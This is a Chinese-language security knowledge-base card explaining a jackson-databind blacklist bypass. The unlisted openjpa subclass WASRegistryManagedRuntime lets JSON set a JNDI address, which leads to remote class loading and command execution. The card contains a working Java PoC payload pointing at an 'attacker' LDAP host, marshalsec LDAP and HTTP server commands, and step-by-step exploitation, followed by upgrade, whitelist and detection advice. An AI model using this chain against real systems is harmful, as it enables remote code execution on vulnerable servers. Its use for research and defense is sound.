---
id: web-java-deser-jackson-openjpa-wasregistrymanagedruntime-jndi-blacklist-bypass
title: 'Jackson-databind issue #2670 黑名单绕过：openjpa 子类 WASRegistryManagedRuntime 的 setRegistryName 注入 JNDI，触发 getTransactionManager lookup'
type: scenario
domain: web
path: web/java/deserialization/jackson
technique: jackson-openjpa-wasregistrymanagedruntime-jndi-blacklist-bypass
tags:
- java
- jackson
- deserialization
- jndi
- openjpa
- gadget
- blacklist-bypass
- ldap
- enable-default-typing
cve: []
affected_versions: jackson-databind < 2.9.10.4（原文明确）
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1199
  verified_at: '2026-12-14T00:40:33+08:00'
  notes: 已对照原文及全部8张图片核对；修正frontmatter标题被YAML井号注释截断为Jackson-databind issue的问题并同步staging；属性名registryName按setter推断已注明；affected_versions小于2.9.10.4按原文填写
url: /docs/web/java/deserialization/jackson/web-java-deser-jackson-openjpa-wasregistrymanagedruntime-jndi-blacklist-bypass/
draft: false
kb_aliases:
- Jackson-databind 2670
- WASRegistryManagedRuntime
- openjpa JNDI gadget
- RegistryManagedRuntime 子类绕过
- setRegistryName JNDI
- jackson-databind 2.9.10.4 绕过
- 子类绕过父类黑名单
---

## 一句话结论

jackson-databind 2.9.10.4 之前的 `SubTypeValidator` 黑名单按类名逐一列举，父类 `org.apache.openjpa.ee.RegistryManagedRuntime` 已在黑名单中，但继承它的子类 `WASRegistryManagedRuntime` 未被列出；开启 `enableDefaultTyping()` 后用多态数组实例化该子类，`setRegistryName` 控制 `_registryName`，再触发 `getTransactionManager()` getter（如反序列化后再次序列化）即执行 `InitialContext.lookup(攻击者 JNDI URL)`，配合低版本 JDK 远程加载恶意类完成命令执行（classpath 需含 openjpa-all）。

## 原理

- **Jackson 多态反序列化**：`enableDefaultTyping()` 无参调用时 DefaultTyping 为 `OBJECT_AND_NON_CONCRETE`——属性类型为 Object 或非具体类型时，按 JSON 中给出的类名实例化，并按属性名调用 setter。攻击者因此可以创建 classpath 上任意有默认构造器的 bean 并控制其字段。
- **黑名单按类名匹配**：`SubTypeValidator` 用 `s.add("全限定类名")` 逐条维护危险类。修复前名单里已有父类 `org.apache.openjpa.ee.RegistryManagedRuntime` 和同包的 `JNDIManagedRuntime`，但没有子类 `WASRegistryManagedRuntime`——按类名匹配的黑名单不会因继承关系自动覆盖子类。
- **继承链上的危险方法**：`WASRegistryManagedRuntime extends RegistryManagedRuntime`，自身没有 lookup；父类 `RegistryManagedRuntime.getTransactionManager()` 中执行 `new InitialContext().lookup(this._registryName)`，`_registryName` 默认值为 `java:comp/TransactionSynchronizationRegistry`。
- **JNDI 地址可控**：父类 `setRegistryName(String)` 把参数赋给 `_registryName`；Jackson 反序列化时按 JSON 属性名（按 setter 命名推断为 `registryName`）调用该 setter，攻击者即可把 JNDI 地址指向自己的 LDAP/RMI 服务。
- **触发时机**：`getTransactionManager()` 是 getter，Jackson 在序列化对象（`writeValueAsString`）或应用层调用该 getter 时才会执行 lookup。原文 PoC 先 `readValue` 完成实例化与 setter 赋值，再用 `writeValueAsString(obj)` 触发——所以利用需要「反序列化后的对象被再次序列化/回显/调用 getter」的触发点，仅有 readValue 不一定会触发。
- **为什么能 RCE**：lookup 连接攻击者 LDAP 后，服务端（低版本 JDK、未禁用远程 codebase）按 LDAP 引用重定向到 HTTP 下载并实例化远程 class，其静态初始化/构造器执行命令；原文以弹出计算器并观察到 HTTP 服务收到 `GET /hello.class` 验证。
- **修复方式**：官方在 `SubTypeValidator` 黑名单中新增 `org.apache.openjpa.ee.WASRegistryManagedRuntime`。仍是黑名单式修复——父类被拉黑后继续找未拉黑的子类即可再绕，属「治标不治本」。

## 触发条件

- jackson-databind < 2.9.10.4（原文影响范围），应用开启 DefaultTyping 或等价的多态类型处理，且接受攻击者可控 JSON。
- classpath 含 openjpa-all（原文测试 2.4.3 版本；该库依赖 com.ibm.websphere 的 uow 包，复现需一并引入）。
- 反序列化后的对象会被再次序列化或调用 `getTransactionManager` getter（回显对象、JSON 再序列化、业务读取事务管理器等）。
- JDK 版本较低或未禁用 JNDI 远程 codebase；高版本 JDK 默认禁止远程加载，需改用本地工厂类等手法。
- 目标可出网访问攻击者的 LDAP/HTTP 服务。

## 利用步骤

1. 确认目标用 Jackson 处理 JSON 且启用了默认类型（多态）；构造多态数组 payload，类型名填 `org.apache.openjpa.ee.WASRegistryManagedRuntime`，属性 `registryName` 填攻击者 LDAP 地址。
2. 启动 marshalsec LDAPRefServer 指向 HTTP 服务，HTTP 目录放置编译好的恶意 class（弹计算器或执行命令）。
3. 目标应用执行 `ObjectMapper.readValue(json, Object.class)`：实例化该子类并调用 `setRegistryName`，`_registryName` 变为攻击者地址。
4. 应用随后对对象执行 `writeValueAsString`（或任何调用 `getTransactionManager` 的逻辑），触发 `InitialContext.lookup(_registryName)`。
5. 目标连接 LDAP，被重定向到 HTTP 下载 class 并实例化，命令执行；攻击侧可观察到 class 文件的 GET 请求。

## PoC

```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
String json = "[\"org.apache.openjpa.ee.WASRegistryManagedRuntime\","
        + "{\"registryName\":\"ldap://attacker:1399/hello\"}]";
Object obj = mapper.readValue(json, Object.class);   // 实例化 + setRegistryName
mapper.writeValueAsString(obj);                       // 触发 getTransactionManager -> lookup
```

```text
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer http://attacker:8787/#hello 1399
python -m SimpleHTTPServer 8787     # 目录下放 hello.class
```

说明：原文 JSON 截图中的属性名被打码，`registryName` 是按 setter 命名推断；复现依赖 openjpa-all 2.4.3 与 com.ibm.websphere uow 依赖。原文实测弹计算器、HTTP 服务记录 `GET /hello.class 200`。仅限授权环境。

## 变体与关联

- [[web-java-deser-jackson-blacklist-bypass-jndiconfiguration-anterosdbcp]]：同为 2.9.10.4 之前的第三方类黑名单绕过 JNDI（构造器 lookup 与 setter lookup 两则）；本卡的核心是「父类已拉黑、子类漏列」的继承链绕过。
- [[web-java-deser-jackson-logback-jndiconnectionsource-lookup]]：同样是 getter 触发 `InitialContext.lookup` 的 Jackson 多态链，可对比触发时机差异。
- [[web-java-deser-jackson-cve-2020-36186-tomcat-dbcp-peruserpooldatasource-jndi]]：setter 控制数据源 JNDI 属性的相近模式。
- [[web-java-deserialization-jackson-thirdparty-jdbcrowsetimpl-jndi-blacklist-bypass]]：黑名单绕过 JNDI 的经典案例。
- 变体：任何「按类名黑名单 + 继承链上有危险方法」的组件都可用未拉黑子类绕过；openjpa 同包的 `JNDIManagedRuntime` 早已被拉黑，本卡只是换了子类入口。
- 边界：Jackson 后续版本改用更系统的 gadget 拦截与 PolymorphicTypeValidator；JDK 高版本禁止远程 codebase 后需改本地工厂（EL/BeanFactory 等）利用；无再次序列化/getter 调用点时链不触发。

## 检测与防御

- **升级**：jackson-databind 至少 ≥ 2.9.10.4（原文口径）；后续仍有多次黑名单绕过，应持续跟进最新安全版本。
- **代码**：不对不可信输入开启 DefaultTyping/多态类型；必须使用时配置 `PolymorphicTypeValidator` 白名单而非黑名单。
- **环境**：升级 JDK 并显式禁止 JNDI 远程 codebase（`com.sun.jndi.ldap.object.trustURLCodebase=false`、`com.sun.jndi.rmi.object.trustURLCodebase=false`）。
- **检测**：JSON 中出现 `org.apache.openjpa.ee.*` 等第三方 gadget 类名与 `ldap://`/`rmi://` 字符串；JVM 进程发起异常 LDAP/RMI 出站连接；SubTypeValidator 历史黑名单类名可作为 WAF/IDS 告警特征。
